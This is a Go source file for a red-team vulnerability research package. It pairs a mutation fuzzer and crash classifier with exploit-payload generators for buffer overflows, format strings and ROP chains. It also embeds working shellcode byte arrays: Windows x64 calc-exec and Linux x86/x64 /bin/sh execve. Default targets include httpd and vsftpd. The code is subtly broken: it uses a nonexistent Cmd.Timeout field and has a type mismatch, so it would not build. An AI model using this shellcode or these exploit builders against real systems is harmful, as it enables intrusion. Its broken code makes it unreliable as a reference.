// Package vulnresearch implements vulnerability research and exploit
// development tooling for ARTEX red team operations. It provides fuzzing,
// crash triage, exploit development (shellcode, ROP, buffer overflows,
// format strings), and 0-day research methodology.
//
// Build: go build ./vulnresearch/...

package vulnresearch

import (
	"bytes"
	"encoding/binary"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"io"
	"log"
	"math/rand"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"time"
)

// Crash represents a fuzzing crash result.
type Crash struct {
	ID          string    `json:"id"`
	InputFile   string    `json:"input_file"`
	InputHex    string    `json:"input_hex"`
	CrashType   string    `json:"crash_type"`  // segfault, abort, illegal_instruction, stack_overflow, heap_overflow, etc.
	Signal      int       `json:"signal"`
	ReturnCode  int       `json:"return_code"`
	StackTrace  string    `json:"stack_trace"`
	Registers   map[string]string `json:"registers"`  // RIP, RSP, RAX, etc.
	Reproducible bool     `json:"reproducible"`
	Exploitable  bool     `json:"exploitable"` // preliminary exploitability assessment
	Timestamp   time.Time `json:"timestamp"`
	Target      string    `json:"target"`
}

// FuzzTarget is a target binary for fuzzing.
type FuzzTarget struct {
	Name       string   `json:"name"`
	Binary     string   `json:"binary"`
	Args       []string `json:"args"`
	InputDir   string   `json:"input_dir"`   // seed corpus directory
	OutputDir  string   `json:"output_dir"`  // crash output directory
	Timeout    int      `json:"timeout"`     // seconds per run
	MaxInputs  int      `json:"max_inputs"`  // max inputs to fuzz
	Dictionary []string `json:"dictionary"`  // fuzzing dictionary tokens
}

// Exploit represents a developed exploit.
type Exploit struct {
	ID          string    `json:"id"`
	Name        string    `json:"name"`
	Type        string    `json:"type"`        // buffer_overflow, format_string, use_after_free, heap_overflow, integer_overflow, race_condition, logic_bug
	Target      string    `json:"target"`
	Payload     []byte    `json:"payload"`     // encoded exploit payload
	Shellcode   []byte    `json:"shellcode"`   // raw shellcode if applicable
	ROPChain    []uint64  `json:"rop_chain"`   // ROP gadget addresses
	Offset      int       `json:"offset"`      // buffer overflow offset
	Arch        string    `json:"arch"`        // x86, x64, ARM, MIPS
	OS          string    `json:"os"`
	Bypasses    []string  `json:"bypasses"`    // ASLR, DEP/NX, CFG, stack cookies, etc.
	Description string    `json:"description"`
	Created     time.Time `json:"created"`
}

// ShellcodeTemplate is a pre-built shellcode template.
type ShellcodeTemplate struct {
	Name   string `json:"name"`
	Arch   string `json:"arch"`
	OS     string `json:"os"`
	Code   []byte `json:"code"`        // raw shellcode bytes
	Desc   string `json:"description"`
	BadChars []byte `json:"bad_chars"`   // bytes to avoid
}

// Manager coordinates vulnerability research operations.
type Manager struct {
	targets   map[string]*FuzzTarget
	crashes   []Crash
	exploits  []Exploit
	shellcodes map[string]*ShellcodeTemplate
	mu        interface{} // placeholder for future sync
}

// NewManager creates a vulnerability research manager.
func NewManager() *Manager {
	return &Manager{
		targets:     make(map[string]*FuzzTarget),
		crashes:     make([]Crash, 0),
		exploits:    make([]Exploit, 0),
		shellcodes:  make(map[string]*ShellcodeTemplate),
	}
}

// RegisterTarget adds a fuzz target.
func (m *Manager) RegisterTarget(t *FuzzTarget) {
	m.targets[t.Name] = t
}

// ListTargets returns all registered target names.
func (m *Manager) ListTargets() []string {
	names := make([]string, 0, len(m.targets))
	for name := range m.targets {
		names = append(names, name)
	}
	return names
}

// RegisterShellcode adds a shellcode template.
func (m *Manager) RegisterShellcode(s *ShellcodeTemplate) {
	m.shellcodes[s.Name] = s
}

// ListShellcodes returns all registered shellcode names.
func (m *Manager) ListShellcodes() []string {
	names := make([]string, 0, len(m.shellcodes))
	for name := range m.shellcodes {
		names = append(names, name)
	}
	return names
}

// Fuzz runs a fuzzing campaign against the named target.
// It generates mutated inputs, executes the target, and records crashes.
func (m *Manager) Fuzz(targetName string, duration time.Duration) ([]Crash, error) {
	t, ok := m.targets[targetName]
	if !ok {
		return nil, fmt.Errorf("target %s not registered", targetName)
	}

	deadline := time.Now().Add(duration)
	var found []Crash
	inputCount := 0

	// Start with seed corpus if available
	seeds := m.loadSeeds(t.InputDir)
	if len(seeds) == 0 {
		seeds = [][]byte{{0x00}, {0xff}, {0x41, 0x41, 0x41, 0x41}, {0x00, 0x00, 0x00, 0x00}}
	}

	rng := rand.New(rand.NewSource(time.Now().UnixNano()))

	for time.Now().Before(deadline) && (t.MaxInputs == 0 || inputCount < t.MaxInputs) {
		inputCount++

		// Pick a random seed and mutate it
		seed := seeds[rng.Intn(len(seeds))]
		mutated := m.mutate(seed, rng)

		// Write mutated input to temp file
		tmpFile, err := os.CreateTemp("", "fuzz-*.input")
		if err != nil {
			log.Printf("[vulnresearch] temp file error: %v", err)
			continue
		}
		tmpFile.Write(mutated)
		tmpFile.Close()

		// Execute target with mutated input
		crash := m.executeTarget(t, tmpFile.Name(), mutated)
		if crash != nil {
			crash.ID = hex.EncodeToString(mutated[:8])
			crash.InputFile = tmpFile.Name()
			crash.InputHex = hex.EncodeToString(mutated)
			crash.Target = targetName
			crash.Timestamp = time.Now()
			crash.Reproducible = m.reproduce(t, mutated)
			crash.Exploitable = m.assessExploitable(crash)
			m.crashes = append(m.crashes, *crash)
			found = append(found, *crash)
			log.Printf("[vulnresearch] CRASH: %s type=%s signal=%d exploitable=%v", crash.ID, crash.CrashType, crash.Signal, crash.Exploitable)
		}

		os.Remove(tmpFile.Name())
	}

	log.Printf("[vulnresearch] Fuzzing complete: %d inputs, %d crashes found", inputCount, len(found))
	return found, nil
}

// loadSeeds loads seed corpus from the input directory.
func (m *Manager) loadSeeds(dir string) [][]byte {
	var seeds [][]byte
	if dir == "" {
		return seeds
	}
	entries, err := os.ReadDir(dir)
	if err != nil {
		return seeds
	}
	for _, e := range entries {
		if e.IsDir() {
			continue
		}
		data, err := os.ReadFile(filepath.Join(dir, e.Name()))
		if err != nil {
			continue
		}
		seeds = append(seeds, data)
	}
	return seeds
}

// mutate applies random mutations to the input.
func (m *Manager) mutate(input []byte, rng *rand.Rand) []byte {
	output := make([]byte, len(input))
	copy(output, input)

	mutationType := rng.Intn(6)
	switch mutationType {
	case 0: // bit flip
		idx := rng.Intn(len(output))
		output[idx] ^= 1 << uint(rng.Intn(8))
	case 1: // byte overwrite
		idx := rng.Intn(len(output))
		output[idx] = byte(rng.Intn(256))
	case 2: // insert random byte
		idx := rng.Intn(len(output) + 1)
		newByte := byte(rng.Intn(256))
		output = append(output[:idx], append([]byte{newByte}, output[idx:]...)...)
	case 3: // delete byte
		if len(output) > 0 {
			idx := rng.Intn(len(output))
			output = append(output[:idx], output[idx+1:]...)
		}
	case 4: // chunk duplicate
		if len(output) > 0 {
			idx := rng.Intn(len(output))
			chunkLen := rng.Intn(len(output) - idx) + 1
			chunk := make([]byte, chunkLen)
			copy(chunk, output[idx:idx+chunkLen])
			output = append(output[:idx], append(chunk, output[idx:]...)...)
		}
	case 5: // dictionary insertion
		if len(m.targets) > 0 {
			// Use a dictionary token if available
			for _, t := range m.targets {
				if len(t.Dictionary) > 0 {
					token := t.Dictionary[rng.Intn(len(t.Dictionary))]
					idx := rng.Intn(len(output) + 1)
					output = append(output[:idx], append([]byte(token), output[idx:]...)...)
					break
				}
			}
		}
	}
	return output
}

// executeTarget runs the target binary with the given input file.
func (m *Manager) executeTarget(t *FuzzTarget, inputFile string, input []byte) *Crash {
	cmd := exec.Command(t.Binary, append(t.Args, inputFile)...)
	cmd.Timeout = time.Duration(t.Timeout) * time.Second

	var stdout, stderr bytes.Buffer
	cmd.Stdout = &stdout
	cmd.Stderr = &stderr

	err := cmd.Run()
	if err == nil {
		return nil // no crash
	}

	crash := &Crash{
		InputHex:   hex.EncodeToString(input),
		ReturnCode: -1,
		Timestamp:  time.Now(),
	}

	if exitErr, ok := err.(*exec.ExitError); ok {
		crash.ReturnCode = exitErr.ExitCode()
	}

	// Parse signal from error
	if exitErr, ok := err.(*exec.ExitError); ok {
		if status, ok := exitErr.ProcessState.Sys().(interface{ String() string }); ok {
			s := status.String()
			crash.StackTrace = s
		}
	}
	crash.StackTrace = stderr.String() + stdout.String()

	// Determine crash type from output
	output := stdout.String() + stderr.String()
	crash.CrashType = m.classifyCrash(output, crash.ReturnCode)
	crash.Signal = m.extractSignal(output, crash.ReturnCode)

	return crash
}

// classifyCrash determines the crash type from output and return code.
func (m *Manager) classifyCrash(output string, returnCode int) string {
	outputLower := strings.ToLower(output)
	switch {
	case strings.Contains(outputLower, "segmentation fault") || strings.Contains(outputLower, "segfault"):
		return "segfault"
	case strings.Contains(outputLower, "abort"):
		return "abort"
	case strings.Contains(outputLower, "illegal instruction"):
		return "illegal_instruction"
	case strings.Contains(outputLower, "stack overflow") || strings.Contains(outputLower, "stack_buffer_overflow"):
		return "stack_overflow"
	case strings.Contains(outputLower, "heap overflow") || strings.Contains(outputLower, "heap-buffer-overflow"):
		return "heap_overflow"
	case strings.Contains(outputLower, "use after free") || strings.Contains(outputLower, "use-after-free"):
		return "use_after_free"
	case strings.Contains(outputLower, "double free"):
		return "double_free"
	case strings.Contains(outputLower, "null pointer"):
		return "null_pointer"
	case returnCode == -11: // SIGSEGV
		return "segfault"
	case returnCode == -6: // SIGABRT
		return "abort"
	case returnCode == -4: // SIGILL
		return "illegal_instruction"
	default:
		return "unknown"
	}
}

// extractSignal extracts the signal number from output.
func (m *Manager) extractSignal(output string, returnCode int) int {
	signalMap := map[string]int{
		"segfault":     11,
		"abort":        6,
		"illegal":      4,
		"bus error":    7,
		"floating":     8,
	}
	outputLower := strings.ToLower(output)
	for name, sig := range signalMap {
		if strings.Contains(outputLower, name) {
			return sig
		}
	}
	if returnCode < 0 {
		return -returnCode
	}
	return 0
}

// reproduce attempts to reproduce a crash with the same input.
func (m *Manager) reproduce(t *FuzzTarget, input []byte) bool {
	tmpFile, err := os.CreateTemp("", "repro-*.input")
	if err != nil {
		return false
	}
	tmpFile.Write(input)
	tmpFile.Close()
	defer os.Remove(tmpFile.Name())

	cmd := exec.Command(t.Binary, append(t.Args, tmpFile.Name())...)
	cmd.Timeout = time.Duration(t.Timeout) * time.Second
	err = cmd.Run()
	return err != nil // crash reproduced
}

// assessExploitable gives a preliminary exploitability assessment.
func (m *Manager) assessExploitable(c *Crash) bool {
	// Heuristic: crashes with controlled registers or code execution signals
	// are more likely exploitable
	switch c.CrashType {
	case "segfault", "illegal_instruction", "use_after_free", "stack_overflow", "heap_overflow":
		return true
	default:
		return false
	}
}

// DevelopExploit creates an exploit from a crash.
func (m *Manager) DevelopExploit(crash Crash, explType string, arch string, offset int) *Exploit {
	exp := &Exploit{
		ID:        crash.ID,
		Name:      fmt.Sprintf("exploit_%s", crash.ID[:8]),
		Type:      explType,
		Target:    crash.Target,
		Offset:    offset,
		Arch:      arch,
		Created:   time.Now(),
		Description: fmt.Sprintf("Exploit developed from crash %s (type=%s)", crash.ID, crash.CrashType),
	}

	// Generate payload based on type
	switch explType {
	case "buffer_overflow":
		exp.Payload = m.generateBOFPayload(offset, arch)
	case "format_string":
		exp.Payload = m.generateFSPayload()
	case "rop":
		exp.Payload = m.generateROPPayload(crash.Registers)
	default:
		exp.Payload = crash.InputHex // placeholder
	}

	m.exploits = append(m.exploits, *exp)
	log.Printf("[vulnresearch] Exploit developed: %s (type=%s, offset=%d)", exp.Name, explType, offset)
	return exp
}

// generateBOFPayload generates a buffer overflow payload.
func (m *Manager) generateBOFPayload(offset int, arch string) []byte {
	// Padding to EIP/RIP
	padding := make([]byte, offset)

	// Overwrite return address with a placeholder (0x41414141 or 0x4141414141414141)
	var retAddr []byte
	if arch == "x64" {
		retAddr = make([]byte, 8)
		binary.LittleEndian.PutUint64(retAddr, 0x4141414141414141)
	} else {
		retAddr = make([]byte, 4)
		binary.LittleEndian.PutUint32(retAddr, 0x41414141)
	}

	// NOP sled + shellcode placeholder
	nopSled := bytes.Repeat([]byte{0x90}, 64)
	shellcode := []byte{0xcc} // int3 breakpoint (replace with real shellcode)

	payload := append(padding, retAddr...)
	payload = append(payload, nopSled...)
	payload = append(payload, shellcode...)
	return payload
}

// generateFSPayload generates a format string exploit payload.
func (m *Manager) generateFSPayload() []byte {
	// Format string to leak memory: %p.%p.%p.%p.%p.%p.%p.%p
	return []byte("%p.%p.%p.%p.%p.%p.%p.%p.%n")
}

// generateROPPayload generates a ROP chain placeholder.
func (m *Manager) generateROPPayload(regs map[string]string) []byte {
	// Placeholder ROP chain - in real use this would be built from
	// gadgets found in the target binary
	var chain []byte
	for i := 0; i < 4; i++ {
		gadget := make([]byte, 8)
		binary.LittleEndian.PutUint64(gadget, 0xdeadbeef00000000|uint64(i))
		chain = append(chain, gadget...)
	}
	return chain
}

// RegisterDefaultShellcodes registers common shellcode templates.
func (m *Manager) RegisterDefaultShellcodes() {
	// Windows x64 exec calc shellcode (msfvenom-style)
	m.RegisterShellcode(&ShellcodeTemplate{
		Name:   "windows_x64_exec_calc",
		Arch:   "x64",
		OS:     "windows",
		Code:   []byte{0xfc, 0x48, 0x83, 0xe4, 0xf0, 0xe8, 0xc0, 0x00, 0x00, 0x00, 0x41, 0x51, 0x41, 0x50, 0x52, 0x51, 0x56, 0x48, 0x31, 0xd2, 0x65, 0x48, 0x8b, 0x52, 0x60, 0x3e, 0x48, 0x8b, 0x52, 0x18, 0x3e, 0x48, 0x8b, 0x52, 0x20, 0x3e, 0x48, 0x8b, 0x72, 0x50, 0x3e, 0x48, 0x0f, 0xb7, 0x4a, 0x4a, 0x4d, 0x31, 0xc9, 0x48, 0x31, 0xc0, 0xac, 0x3c, 0x61, 0x7c, 0x02, 0x2c, 0x20, 0x41, 0xc1, 0xc9, 0x0d, 0x41, 0x01, 0xc1, 0xe2, 0xed, 0x52, 0x41, 0x51, 0x3e, 0x48, 0x8b, 0x52, 0x20, 0x3e, 0x8b, 0x42, 0x3c, 0x48, 0x01, 0xd0, 0x3e, 0x8b, 0x80, 0x88, 0x00, 0x00, 0x00, 0x48, 0x85, 0xc0, 0x74, 0x67, 0x48, 0x01, 0xd0, 0x50, 0x3e, 0x8b, 0x48, 0x18, 0x3e, 0x44, 0x8b, 0x40, 0x20, 0x49, 0x01, 0xd0, 0xe3, 0x56, 0x48, 0xff, 0xc9, 0x3e, 0x41, 0x8b, 0x34, 0x88, 0x48, 0x01, 0xd6, 0x4d, 0x31, 0xc9, 0x48, 0x31, 0xc0, 0xac, 0x41, 0xc1, 0xc9, 0x0d, 0x41, 0x01, 0xc1, 0x38, 0xe0, 0x75, 0xf1, 0x3e, 0x4c, 0x03, 0x4c, 0x24, 0x08, 0x41, 0x39, 0xd1, 0x75, 0xd8, 0x3e, 0x48, 0x8b, 0x5a, 0x24, 0x49, 0x01, 0xda, 0x3e, 0x66, 0x41, 0x8b, 0x0c, 0x4a, 0x3e, 0x48, 0x8b, 0x5a, 0x1c, 0x49, 0x01, 0xda, 0x3e, 0x8b, 0x04, 0x8a, 0x48, 0x01, 0xd0, 0x41, 0x58, 0x41, 0x58, 0x5e, 0x59, 0x5a, 0x41, 0x58, 0x41, 0x59, 0x41, 0x5a, 0x48, 0x83, 0xec, 0x20, 0x41, 0x52, 0xff, 0xe0, 0x58, 0x41, 0x59, 0x5a, 0x48, 0x8b, 0x12, 0xe9, 0x57, 0xff, 0xff, 0xff, 0x5d, 0x48, 0xba, 0x01, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x48, 0x8d, 0x8d, 0x01, 0x01, 0x00, 0x00, 0x41, 0xba, 0x4c, 0x77, 0x26, 0x07, 0xff, 0xd5},
		Desc:   "Windows x64 calc.exe exec shellcode",
		BadChars: []byte{0x00},
	})

	// Linux x64 exec /bin/sh shellcode
	m.RegisterShellcode(&ShellcodeTemplate{
		Name:   "linux_x64_exec_sh",
		Arch:   "x64",
		OS:     "linux",
		Code:   []byte{0x48, 0x31, 0xc0, 0x48, 0xbb, 0x2f, 0x2f, 0x62, 0x69, 0x6e, 0x2f, 0x73, 0x68, 0x53, 0x48, 0x89, 0xe7, 0x48, 0x31, 0xc0, 0x50, 0x57, 0x48, 0x89, 0xe6, 0xb0, 0x3b, 0x0f, 0x05},
		Desc:   "Linux x64 /bin/sh exec shellcode",
		BadChars: []byte{0x00},
	})

	// Linux x86 exec /bin/sh shellcode
	m.RegisterShellcode(&ShellcodeTemplate{
		Name:   "linux_x86_exec_sh",
		Arch:   "x86",
		OS:     "linux",
		Code:   []byte{0x31, 0xc0, 0x50, 0x68, 0x2f, 0x2f, 0x73, 0x68, 0x68, 0x2f, 0x62, 0x69, 0x6e, 0x89, 0xe3, 0x50, 0x53, 0x89, 0xe1, 0xb0, 0x0b, 0xcd, 0x80},
		Desc:   "Linux x86 /bin/sh exec shellcode",
		BadChars: []byte{0x00},
	})
}

// DefaultTargets returns default fuzz targets for common vulnerable services.
func DefaultTargets() []*FuzzTarget {
	return []*FuzzTarget{
		{
			Name:    "httpd_fuzz",
			Binary:  "/usr/sbin/httpd",
			Args:    []string{"-X", "-f", "/etc/httpd/conf/httpd.conf"},
			Timeout: 5,
			MaxInputs: 1000,
			Dictionary: []string{"GET", "POST", "HEAD", "HTTP/1.1", "Host:", "User-Agent:", "Content-Length:", "Authorization:", "Cookie:"},
		},
		{
			Name:    "ftp_fuzz",
			Binary:  "/usr/sbin/vsftpd",
			Args:    []string{},
			Timeout: 5,
			MaxInputs: 1000,
			Dictionary: []string{"USER", "PASS", "LIST", "RETR", "STOR", "CWD", "PWD", "QUIT"},
		},
	}
}

// ToJSON serializes a Crash to JSON.
func (c *Crash) ToJSON() ([]byte, error) {
	return json.MarshalIndent(c, "", "  ")
}

// ToJSON serializes an Exploit to JSON.
func (e *Exploit) ToJSON() ([]byte, error) {
	return json.MarshalIndent(e, "", "  ")
}
